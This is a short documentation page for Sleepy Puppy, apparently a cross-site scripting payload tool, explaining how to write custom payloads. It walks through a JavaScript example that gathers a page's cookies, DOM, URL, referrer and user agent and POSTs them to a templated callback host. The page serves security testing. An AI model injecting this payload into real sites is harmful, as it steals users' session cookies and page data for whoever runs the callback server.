# Writing Your Own JavaScripts
The default JavaScript and the other examples that ship with Sleepy Puppy should cover most use cases.  However for some circumstances you may need to customize these JavaScripts or create your own.  

For reference, lets step through one of the JavaScripts: Default without Screenshot.  We will use this one because it is very straightforward.  

#Default without Screenshot
```javascript
function capture(){
          var user_agent = navigator.userAgent;
          var uri = document.URL;
          var referrer = document.referrer;
          var cookies = document.cookie;
          var dom = document.documentElement.outerHTML;
          var payload = {{payload}};
          var assessment = {{assessment}};
        $.ajax({
                type: "POST",
                url: "{{callback_protocol}}://{{hostname}}/callbacks",
                data: {
                  uri: uri,
                  payload: payload,
                  referrer: referrer,
                  cookies: cookies,
                  user_agent: user_agent,
                  dom: dom,
                  assessment: assessment
                  }
          }).done(function (respond) {
            console.log(respond);
        });
}
//invocation
$(document).ready(capture());
```

The script 'default without screenshot', provides comprehensive metadata collection without generating a screenshot.  When we use the capture model, we can post the required metadata back to /callbacks and screenshots with identifier back to /up.

We have included all required metadata including uri,payload,referrer,cookies,user_agent,dom,assessment.  We also leveraged the templates \{\{callback_protocol}} and \{\{hostname}} so those fields will be filled in correctly by Sleepy Puppy.  
